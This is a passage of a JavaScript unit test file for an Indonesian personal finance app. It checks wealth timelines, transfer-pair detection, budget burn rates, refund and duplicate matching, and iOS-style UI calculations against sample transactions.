    const wallets = [{ id: 'w1', name: 'BCA', current_balance: 1500000 }];
    const transactions = [
      { id: 1, amount: 500000, transaction_date: '2026-12-28', description: 'Gaji bonus', categories: { name: 'Bonus', type: 'income' } },
      { id: 2, amount: 100000, transaction_date: '2026-12-28', description: 'Makan', categories: { name: 'Makan', type: 'expense' } },
      { id: 3, amount: 200000, transaction_date: '2026-12-27', description: 'Bensin', categories: { name: 'Transport', type: 'expense' } },
    ];

    const timeline = buildWealthTimeline({ wallets, transactions, rangeKey: '7d', now });
    assert.equal(timeline.points.length, 7);
    const todayPt = timeline.points[6];
    const yesterdayPt = timeline.points[5];
    const dec26Pt = timeline.points[4];

    assert.equal(todayPt.date, '2026-12-28');
    assert.equal(todayPt.balance, 1500000);
    assert.equal(todayPt.net, 400000);
    assert.equal(todayPt.topTx.id, 1);

    assert.equal(yesterdayPt.date, '2026-12-27');
    assert.equal(yesterdayPt.balance, 1100000);
    assert.equal(yesterdayPt.net, -200000);

    assert.equal(dec26Pt.date, '2026-12-26');
    assert.equal(dec26Pt.balance, 1300000);
    assert.equal(timeline.delta, 200000);
    assert.equal(timeline.isPositive, true);
  });

  it('builds valid SVG paths, handles flat balances safely, and maps pointer coordinates', () => {
    const flat = buildScrubberSvgGeometry([
      { date: '2026-12-27', balance: 500000 },
      { date: '2026-12-28', balance: 500000 },
    ], { width: 400, height: 200, padX: 10, padY: 20 });

    assert.equal(flat.coords.length, 2);
    assert.equal(flat.coords[0].y, flat.coords[1].y);
    assert.ok(flat.linePath.startsWith('M '));
    assert.ok(flat.areaPath.endsWith('Z'));

    const idxLeft = findNearestPointIndex(flat.coords, 0, { left: 100, width: 300 });
    const idxRight = findNearestPointIndex(flat.coords, 500, { left: 100, width: 300 });
    assert.equal(idxLeft, 0);
    assert.equal(idxRight, 1);
  });
});

describe('Transfer Pair Auto-Detector V4.3 (transferPairDetectorV43)', () => {
  const wallets = [
    { id: 'w-bca', name: 'BCA' },
    { id: 'w-gopay', name: 'GoPay' },
  ];

  it('detects exact matches and Indonesian top-up admin fees within time window', () => {
    const items = [
      {
        id: 'out-1',
        type: 'expense',
        amount: 101000,
        description: 'Top up GoPay',
        source_app: 'myBCA',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-28',
        captured_at: '2026-12-28T10:00:00Z',
      },
      {
        id: 'in-1',
        type: 'income',
        amount: 100000,
        description: 'Isi saldo dari BCA',
        source_app: 'GoPay',
        wallet_id: 'w-gopay',
        transaction_date: '2026-12-28',
        captured_at: '2026-12-28T10:01:30Z',
      },
      {
        id: 'solo-1',
        type: 'expense',
        amount: 25000,
        description: 'Kopi Kenangan',
        source_app: 'myBCA',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-28',
        captured_at: '2026-12-28T10:05:00Z',
      },
    ];

    const pairs = detectInboxTransferPairs(items, wallets);
    assert.equal(pairs.length, 1);
    assert.equal(pairs[0].outgoing.id, 'out-1');
    assert.equal(pairs[0].incoming.id, 'in-1');
    assert.equal(pairs[0].transferAmount, 100000);
    assert.equal(pairs[0].adminFee, 1000);
    assert.ok(pairs[0].confidence >= 80);

    const active = partitionInboxWithPairs(items, wallets);
    assert.equal(active.activePairs.length, 1);
    assert.deepEqual(active.standaloneItems.map((i) => i.id), ['solo-1']);

    const dismissed = partitionInboxWithPairs(items, wallets, new Set([pairs[0].id]));
    assert.equal(dismissed.activePairs.length, 0);
    assert.equal(dismissed.standaloneItems.length, 3);
  });

  it('rejects same-wallet pairs, out-of-window pairs, excessive fees, and tiny fee-bearing pairs', () => {
    const items = [
      { id: 'same-out', type: 'expense', amount: 50000, wallet_id: 'w-bca', source_app: 'BCA', captured_at: '2026-12-28T10:00:00Z' },
      { id: 'same-in', type: 'income', amount: 50000, wallet_id: 'w-bca', source_app: 'BCA', captured_at: '2026-12-28T10:01:00Z' },
      { id: 'late-out', type: 'expense', amount: 200000, wallet_id: 'w-bca', source_app: 'myBCA', captured_at: '2026-12-28T08:00:00Z' },
      { id: 'late-in', type: 'income', amount: 200000, wallet_id: 'w-gopay', source_app: 'GoPay', captured_at: '2026-12-28T09:30:00Z' },
      { id: 'bigfee-out', type: 'expense', amount: 115000, wallet_id: 'w-bca', source_app: 'myBCA', captured_at: '2026-12-28T10:00:00Z' },
      { id: 'bigfee-in', type: 'income', amount: 100000, wallet_id: 'w-gopay', source_app: 'GoPay', captured_at: '2026-12-28T10:01:00Z' },
      { id: 'tiny-out', type: 'expense', amount: 4000, wallet_id: 'w-bca', source_app: 'myBCA', captured_at: '2026-12-28T10:00:00Z' },
      { id: 'tiny-in', type: 'income', amount: 3000, wallet_id: 'w-gopay', source_app: 'GoPay', captured_at: '2026-12-28T10:01:00Z' },
    ];

    assert.equal(detectInboxTransferPairs(items, wallets).length, 0);

    const catId = pickDefaultAdminFeeCategoryId([
      { id: 1, name: 'Makan', type: 'expense' },
      { id: 2, name: 'Biaya Admin Bank', type: 'expense' },
      { id: 3, name: 'Gaji', type: 'income' },
    ]);
    assert.equal(catId, '2');
  });
});

describe('Liquid Jars & Budget Burn-Rate V4.3 (goalsAndBurnRateV43)', () => {
  it('clamps liquid fill levels cleanly and maps legacy indigo to non-purple ocean blue', () => {
    assert.equal(computeLiquidFillLevel(0), 0);
    assert.equal(computeLiquidFillLevel(-10), 0);
    assert.equal(computeLiquidFillLevel(50), 51);
    assert.equal(computeLiquidFillLevel(100), 100);
    assert.equal(computeLiquidFillLevel(140), 100);

    const ocean = getLiquidJarTheme('indigo');
    assert.equal(ocean.label, 'Ocean');
    assert.ok(!ocean.badgeBg.includes('purple') && !ocean.badgeBg.includes('violet'));
  });

  it('computes burn velocity, projected exhaust day, and over-budget states accurately', () => {
    const midMonth = new Date(2026, 11, 10, 12, 0, 0); // Dec 10 of 31 days

    const hot = calculateBudgetBurnMetrics({ budgetAmount: 1550000, spent: 1000000, now: midMonth });
    assert.equal(hot.daysInMonth, 31);
    assert.equal(hot.dayOfMonth, 10);
    assert.equal(hot.daysRemaining, 22);
    assert.equal(hot.status, 'hot');
    assert.equal(hot.velocity, 2);
    assert.equal(hot.projectedExhaustDay, 16);
    assert.ok(hot.projectionText.includes('tgl 16'));

    const calm = calculateBudgetBurnMetrics({ budgetAmount: 3100000, spent: 500000, now: midMonth });
    assert.equal(calm.status, 'calm');
    assert.equal(calm.velocity, 0.5);

    const over = calculateBudgetBurnMetrics({ budgetAmount: 500000, spent: 620000, now: midMonth });
    assert.equal(over.status, 'over');
    assert.equal(over.overAmount, 120000);
    assert.equal(over.remaining, 0);
  });

  it('computes global Safe-to-Spend deducting today spending from start-of-day daily allowance', () => {
    const now = new Date(2026, 11, 22, 12, 0, 0); // Dec 22 -> 10 days remaining incl today
    const budgets = [{ category_id: 1, amount: 1000000 }];
    const transactions = [
      { category_id: 1, amount: 100000, transaction_date: '2026-12-10', categories: { type: 'expense' } },
      { category_id: 1, amount: 40000, transaction_date: '2026-12-22', categories: { type: 'expense' } },
      { category_id: 99, amount: 500000, transaction_date: '2026-12-22', categories: { type: 'expense' } }, // unbudgeted ignored
    ];

    const safe = calculateGlobalSafeToSpend({ budgets, transactions, now });
    assert.equal(safe.daysRemaining, 10);
    assert.equal(safe.totalSpent, 140000);
    assert.equal(safe.spentToday, 40000);
    // Start of Dec 22 remaining = 900,000 / 10 days = 90,000/day; after spending 40,000 today -> 50,000 left today.
    assert.equal(safe.safePerDay, 90000);
    assert.equal(safe.safeTodayRemaining, 50000);
  });
});

describe('In-Memory Tab View & Height Cache (tabViewCacheV43)', () => {
  it('isolates cached snapshots per userId, validates heights, and clears cleanly', () => {
    clearAllTabCaches();

    const snapshot = { allTx: [{ id: 1 }] };
    setTabCache('home', 'user-a', snapshot);
    assert.deepEqual(getTabCache('home', 'user-a'), snapshot);
    assert.equal(getTabCache('home', 'user-b'), null);
    assert.equal(getTabCache('home', ''), null);
    assert.equal(getTabCache('', 'user-a'), null);

    setTabHeight('/rekap', 2480.7);
    assert.equal(getTabHeight('/rekap'), 2481);
    setTabHeight('/invalid', Number.NaN);
    setTabHeight('/negative', -120);
    assert.equal(getTabHeight('/invalid'), 0);
    assert.equal(getTabHeight('/negative'), 0);
    assert.equal(getTabHeight('/missing'), 0);

    clearAllTabCaches();
    assert.equal(getTabCache('home', 'user-a'), null);
    assert.equal(getTabHeight('/rekap'), 0);

    // invalidateTabDataCache clears stale snapshots while keeping measured heights
    setTabCache('home', 'user-a', snapshot);
    setTabHeight('/rekap', 1920);
    invalidateTabDataCache();
    assert.equal(getTabCache('home', 'user-a'), null);
    assert.equal(getTabHeight('/rekap'), 1920);

    // UI_EVENTS.TRANSACTIONS_CHANGED automatically invalidates cached tab data
    setTabCache('home', 'user-a', snapshot);
    dispatchUiEvent(UI_EVENTS.TRANSACTIONS_CHANGED);
    assert.equal(getTabCache('home', 'user-a'), null);
    assert.equal(getTabHeight('/rekap'), 1920);
  });
});

describe('iOS Spatial Physics & Craft V4.4 (iosSpatialV44)', () => {
  it('computes Spatial Sheet-Stack backdrop styles and rubber-band dismiss thresholds', () => {
    assert.deepEqual(computeSpatialBackdropStyle({ openCount: 0, dragProgress: 0 }), {
      active: false,
      scale: 1,
      translateY: 0,
      radiusPx: 0,
      brightness: 1,
    });

    const oneOpen = computeSpatialBackdropStyle({ openCount: 1, dragProgress: 0 });
    assert.equal(oneOpen.active, true);
    assert.equal(oneOpen.scale, 0.935);
    assert.equal(oneOpen.radiusPx, 28);

    const stacked = computeSpatialBackdropStyle({ openCount: 2, dragProgress: 0 });
    assert.ok(stacked.scale < oneOpen.scale);

    const midDrag = computeSpatialBackdropStyle({ openCount: 1, dragProgress: 0.5 });
    assert.ok(midDrag.scale > oneOpen.scale && midDrag.scale < 1);
    assert.equal(midDrag.radiusPx, 14);

    const fullyDragged = computeSpatialBackdropStyle({ openCount: 1, dragProgress: 1 });
    assert.equal(fullyDragged.scale, 1);
    assert.equal(fullyDragged.radiusPx, 0);

    assert.equal(computeSheetDragDismiss({ dy: 110, durationMs: 400 }), true);
    assert.equal(computeSheetDragDismiss({ dy: 52, durationMs: 70 }), true);
    assert.equal(computeSheetDragDismiss({ dy: 52, durationMs: 360 }), false);
    assert.equal(computeSheetDragDismiss({ dy: -20, durationMs: 50 }), false);
  });

  it('computes upper-semicircle Radial Spring Fan positions and magnetic hover detection', () => {
    RADIAL_FAB_ACTIONS.forEach((action) => {
      assert.ok(typeof action.shortLabel === 'string' && action.shortLabel.trim().length > 0, `expected shortLabel for ${action.id}`);
    });

    const positions = computeRadialFanPositions(RADIAL_FAB_ACTIONS, 92);
    assert.equal(positions.length, 4);
    positions.forEach((pos) => {
      assert.ok(pos.y < 0, `expected upper semicircle y < 0 for ${pos.id}`);
    });

    // Deadzone at center returns null
    assert.equal(findHoveredRadialAction({ dx: 0, dy: 0, positions }), null);
    assert.equal(findHoveredRadialAction({ dx: 12, dy: -10, positions }), null);

    // Dragging directly onto each action selects it accurately
    for (const target of positions) {
      const hit = findHoveredRadialAction({ dx: target.x, dy: target.y, positions });
      assert.equal(hit?.id, target.id);
    }

    // Sweeping far past the arc still snaps by angular sector
    const scanTarget = positions.find((p) => p.id === 'scan');
    const sweptHit = findHoveredRadialAction({
      dx: scanTarget.x * 1.8,
      dy: scanTarget.y * 1.8,
      positions,
    });
    assert.equal(sweptHit?.id, 'scan');

    // Desktop top-bar variant fans downward with accurate hover and sector snapping
    const downPositions = computeRadialFanPositions(RADIAL_FAB_ACTIONS, 104, 'down');
    assert.equal(downPositions.length, 4);
    downPositions.forEach((pos) => {
      assert.ok(pos.y > 0, `expected lower semicircle y > 0 for ${pos.id}`);
    });
    for (const target of downPositions) {
      const hit = findHoveredRadialAction({ dx: target.x, dy: target.y, positions: downPositions });
      assert.equal(hit?.id, target.id);
      const sweptDownHit = findHoveredRadialAction({
        dx: target.x * 1.8,
        dy: target.y * 1.8,
        positions: downPositions,
      });
      assert.equal(sweptDownHit?.id, target.id);
    }
  });

  it('aggregates 3D Cover Flow months chronologically with MoM delta and computes 3D perspective transforms', () => {
    const now = new Date(2026, 11, 29, 12, 0, 0); // Dec 2026
    const tx = [
      { amount: 1000000, transaction_date: '2026-11-10', categories: { type: 'expense' } },
      { amount: 5000000, transaction_date: '2026-11-01', categories: { type: 'income' } },
      { amount: 750000, transaction_date: '2026-12-05', categories: { type: 'expense' } },
      { amount: 2000000, transaction_date: '2026-12-02', categories: { type: 'income' } },
    ];
    const cards = buildCoverFlowMonths(tx, now);
    assert.ok(cards.length >= 7); // at least 6 months + 'all'
    assert.equal(cards[cards.length - 1].key, 'all');
    assert.equal(cards[cards.length - 1].expense, 1750000);
    assert.equal(cards[cards.length - 1].income, 7000000);

    const decCard = cards.find((c) => c.key === '2026-12');
    assert.ok(decCard);
    assert.equal(decCard.expense, 750000);
    assert.equal(decCard.income, 2000000);
    assert.equal(decCard.net, 1250000);
    assert.equal(decCard.expenseDeltaPct, -25);
    assert.equal(decCard.startDate, '2026-12-01');
    assert.equal(decCard.endDate, '2026-12-31');

    const center = computeCoverFlowCardTransform(0);
    assert.equal(center.visible, true);
    assert.equal(center.rotateY, 0);
    assert.equal(center.scale, 1);
    assert.equal(center.opacity, 1);

    const left = computeCoverFlowCardTransform(-1);
    const right = computeCoverFlowCardTransform(1);
    assert.equal(left.x, -right.x);
    assert.equal(left.rotateY, -right.rotateY);
    assert.ok(left.scale < 1);

    const far = computeCoverFlowCardTransform(3.2);
    assert.equal(far.visible, false);
    assert.equal(far.opacity, 0);
  });

  it('buffers cashflow pulses for single consumption and respects expiry window', () => {
    const emitted = triggerCashflowPulse({ type: 'income', amount: 150000, walletId: 'w-bca' });
    assert.equal(emitted.type, 'income');
    assert.equal(emitted.amount, 150000);
    assert.equal(emitted.walletId, 'w-bca');

    const first = consumePendingCashflowPulse(8000);
    assert.equal(first?.amount, 150000);
    assert.equal(consumePendingCashflowPulse(8000), null);
  });
});

describe('iOS Tactile Craft & Auto-Shield V4.5 (iosCraftAndShieldV45)', () => {
  it('hides and preserves internal refund-of: and refund-by: tags across user tag edits', () => {
    assert.equal(isInternalSystemTag('refund-of:42'), true);
    assert.equal(isInternalSystemTag('refund-by:99'), true);
    assert.equal(isInternalSystemTag('refund'), false);

    const original = ['refund', 'refund-of:42', 'kopi', 'time:10:15'];
    assert.deepEqual(visibleUserTags(original), ['refund', 'kopi']);

    const merged = mergeEditedTransactionTags(original, 'refund, makan', '', '10:30');
    assert.ok(merged.includes('refund-of:42'));
    assert.ok(merged.includes('time:10:30'));
    assert.ok(merged.includes('refund'));
    assert.ok(merged.includes('makan'));
  });

  it('handles Apple Glass Keypad input, auto-scaling typography, and swipe-to-backspace threshold', () => {
    assert.equal(applyKeypadInput('', '000'), '');
    assert.equal(applyKeypadInput('0', '5'), '5');
    assert.equal(applyKeypadInput('15', '000'), '15000');
    assert.equal(applyKeypadInput('15000', '+'), '15000+');
    assert.equal(applyKeypadInput('15000+', '×'), '15000×');
    assert.equal(applyKeypadInput('15000+5000', 'EVAL'), '20000');
    assert.equal(applyKeypadInput('20000', 'BACKSPACE'), '2000');
    assert.equal(applyKeypadInput('2000', 'CLEAR'), '');

    const shortScale = computeAmountDisplayScale('25.000');
    const longScale = computeAmountDisplayScale('1.250.000.000.000');
    assert.notEqual(shortScale, longScale);

    assert.equal(shouldTriggerSwipeBackspace({ dx: -48, dy: 8 }), true);
    assert.equal(shouldTriggerSwipeBackspace({ dx: 45, dy: 5 }), true);
    assert.equal(shouldTriggerSwipeBackspace({ dx: -20, dy: 2 }), false);
    assert.equal(shouldTriggerSwipeBackspace({ dx: -42, dy: 40 }), false);
  });

  it('computes Live Activity summary priority across inbox, over-budget, tight-pacing, bill, and calm states', () => {
    const now = new Date(2026, 11, 20, 12, 0, 0); // Dec 20, 2026 (12 days left incl. today)

    const inboxState = buildLiveActivitySummary({
      inboxItems: [{ id: 'i1' }, { id: 'i2' }],
      budgets: [{ amount: 1200000, category_id: 1 }],
      transactions: [],
      subscriptions: [],
      now,
    });
    assert.equal(inboxState.status, 'inbox');
    assert.equal(inboxState.pendingInboxCount, 2);
    assert.equal(inboxState.hasSignal, true);

    const overState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [{ amount: 1200000, category_id: 1 }], // 100k/day
      transactions: [
        { amount: 150000, category_id: 1, transaction_date: '2026-12-20', categories: { type: 'expense' } },
      ],
      now,
    });
    assert.equal(overState.status, 'over');
    assert.ok(overState.safeTodayRemaining < 0);

    // Monthly over-budget with Rp0 spent on budgeted category today (exact Transport live DB reproduction)
    const monthlyOverZeroTodayState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [{ amount: 350000, category_id: 75, categories: { name: 'Transport' } }],
      transactions: [
        { amount: 458000, category_id: 75, transaction_date: '2026-12-18', categories: { type: 'expense' } },
        { amount: 22500, category_id: 66, transaction_date: '2026-12-20', categories: { type: 'expense' } },
        { amount: 1000000, category_id: 77, transaction_date: '2026-12-05', categories: { type: 'income' } },
      ],
      subscriptions: [],
      now,
    });
    assert.equal(monthlyOverZeroTodayState.status, 'over');
    assert.equal(monthlyOverZeroTodayState.isMonthlyOverBudget, true);
    assert.equal(monthlyOverZeroTodayState.budgetOverAmount, 108000);
    assert.equal(monthlyOverZeroTodayState.budgetMonthPct, 131);
    assert.equal(monthlyOverZeroTodayState.pacingPct, 100);
    assert.equal(monthlyOverZeroTodayState.todayExpense, 22500);
    assert.equal(monthlyOverZeroTodayState.monthIncome, 1000000);
    assert.equal(monthlyOverZeroTodayState.monthExpense, 480500);
    assert.equal(monthlyOverZeroTodayState.monthNet, 519500);
    assert.equal(monthlyOverZeroTodayState.monthTxCount, 3);
    assert.equal(monthlyOverZeroTodayState.topBudgetName, 'Transport');

    const tightState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [{ amount: 1200000, category_id: 1 }], // 100k/day
      transactions: [
        { amount: 85000, category_id: 1, transaction_date: '2026-12-20', categories: { type: 'expense' } },
      ],
      now,
    });
    assert.equal(tightState.status, 'tight');
    assert.equal(tightState.pacingPct, 85);

    const billState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [],
      transactions: [],
      subscriptions: [{ id: 7, name: 'Internet', amount: 250000, due_date: 22, category_id: 2 }],
      now,
    });
    assert.equal(billState.status, 'bill');
    assert.equal(billState.compactLabel, 'Tagihan H-2');

    const calmState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [{ amount: 1200000, category_id: 1 }],
      transactions: [],
      subscriptions: [],
      now,
    });
    assert.equal(calmState.status, 'calm');
    assert.equal(calmState.hasSignal, true);

    // Unbudgeted transactions still populate todayIncome/todayExpense/todayNet/todayTxCount and keep Dynamic Island active
    const unbudgetedTodayState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [],
      transactions: [
        { amount: 10000, category_id: 99, transaction_date: '2026-12-20', categories: { type: 'expense' } },
        { amount: 2500, category_id: 98, transaction_date: '2026-12-20', categories: { type: 'expense' } },
        { amount: 50000, category_id: 97, transaction_date: '2026-12-20', categories: { type: 'income' } },
        { amount: 20000, category_id: 99, transaction_date: '2026-12-19', categories: { type: 'expense' } },
      ],
      subscriptions: [],
      now,
    });
    assert.equal(unbudgetedTodayState.hasSignal, true);
    assert.equal(unbudgetedTodayState.todayExpense, 12500);
    assert.equal(unbudgetedTodayState.todayIncome, 50000);
    assert.equal(unbudgetedTodayState.todayNet, 37500);
    assert.equal(unbudgetedTodayState.todayTxCount, 3);
    assert.equal(unbudgetedTodayState.monthIncome, 50000);
    assert.equal(unbudgetedTodayState.monthExpense, 32500);
    assert.equal(unbudgetedTodayState.monthNet, 17500);
    assert.equal(unbudgetedTodayState.monthTxCount, 4);

    const emptyState = buildLiveActivitySummary({
      inboxItems: [],
      budgets: [],
      transactions: [],
      subscriptions: [],
      now,
    });
    assert.equal(emptyState.hasSignal, true);
    assert.equal(emptyState.todayTxCount, 0);
  });

  it('detects 10-min duplicate entries with offsetless UTC timestamps and 7-day refund/cashback matches', () => {
    const existing = [
      {
        id: 101,
        amount: 28000,
        description: 'Kopi Kenangan',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-30',
        created_at: '2026-12-30T10:00:00.000000', // offsetless UTC
        tags: [],
        categories: { type: 'expense' },
      },
      {
        id: 102,
        amount: 120000,
        description: 'Tokopedia Jaket',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-27',
        created_at: '2026-12-27T08:00:00.000000',
        tags: [],
        categories: { type: 'expense' },
      },
      {
        id: 103,
        amount: 50000,
        description: 'Shopee Sepatu',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-26',
        created_at: '2026-12-26T08:00:00.000000',
        tags: ['refunded', 'refund-by:200'],
        categories: { type: 'expense' },
      },
    ];

    // Inside 10-minute window with offsetless vs +00:00 timestamps
    const dupHit = findDuplicateTransactionCandidate({
      candidate: {
        id: 999,
        amount: 28000,
        description: 'Kopi Kenangan Qris',
        wallet_id: 'w-bca',
        type: 'expense',
        created_at: '2026-12-30T10:06:00.000+00:00',
      },
      existingTransactions: existing,
      windowMinutes: 10,
    });
    assert.equal(dupHit?.duplicateTx.id, 101);
    assert.equal(dupHit?.minutesAgo, 6);

    // Outside 10-minute window -> null
    assert.equal(
      findDuplicateTransactionCandidate({
        candidate: {
          id: 999,
          amount: 28000,
          description: 'Kopi Kenangan',
          wallet_id: 'w-bca',
          type: 'expense',
          created_at: '2026-12-30T10:25:00.000+00:00',
        },
        existingTransactions: existing,
        windowMinutes: 10,
      }),
      null,
    );

    // Different wallet -> null
    assert.equal(
      findDuplicateTransactionCandidate({
        candidate: {
          id: 999,
          amount: 28000,
          description: 'Kopi Kenangan',
          wallet_id: 'w-tunai',
          type: 'expense',
          created_at: '2026-12-30T10:03:00.000+00:00',
        },
        existingTransactions: existing,
        windowMinutes: 10,
      }),
      null,
    );

    // Full refund within 7 days
    const fullRefund = findRefundMatchCandidate({
      incomeTx: {
        id: 301,
        amount: 120000,
        description: 'Tokopedia Batal',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-30',
      },
      existingTransactions: existing,
      maxDaysBack: 7,
    });
    assert.equal(fullRefund?.expenseTx.id, 102);
    assert.equal(fullRefund?.matchType, 'full_refund');
    assert.equal(fullRefund?.daysAgo, 3);

    // Partial cashback keyword match
    const partialRefund = findRefundMatchCandidate({
      incomeTx: {
        id: 302,
        amount: 15000,
        description: 'Cashback Tokopedia',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-30',
      },
      existingTransactions: existing,
      maxDaysBack: 7,
    });
    assert.equal(partialRefund?.expenseTx.id, 102);
    assert.equal(partialRefund?.matchType, 'partial_refund');

    // Already-refunded expense (id 103) is excluded
    const excluded = findRefundMatchCandidate({
      incomeTx: {
        id: 303,
        amount: 50000,
        description: 'Refund Shopee Sepatu',
        wallet_id: 'w-bca',
        transaction_date: '2026-12-30',
      },
      existingTransactions: existing,
      maxDaysBack: 7,
    });
    assert.equal(excluded, null);

    // Tag linking stays deduplicated and consistent
    assert.deepEqual(buildRefundLinkedTags(['kopi'], 102, 'income'), ['kopi', 'refund', 'refund-of:102']);
    assert.deepEqual(buildRefundLinkedTags(['belanja', 'refunded'], 301, 'expense'), ['belanja', 'refunded', 'refund-by:301']);
  });
});



